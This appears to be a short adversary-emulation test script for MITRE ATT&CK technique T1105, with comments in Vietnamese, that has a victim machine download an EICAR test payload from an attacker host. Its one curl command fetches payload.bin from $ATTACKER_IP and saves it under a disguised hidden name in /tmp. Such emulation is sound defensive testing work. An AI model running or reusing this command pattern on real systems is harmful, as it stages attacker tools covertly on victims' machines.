# id: T1105-tool-transfer
# attack: T1105
# tactic: command-and-control
# name: Máy nạn nhân tải công cụ độc hại (mẫu EICAR) từ máy attacker qua HTTP
# executor: victim-user
curl -s -o /tmp/.cache-update "http://$ATTACKER_IP:8000/payload.bin"
sleep 2
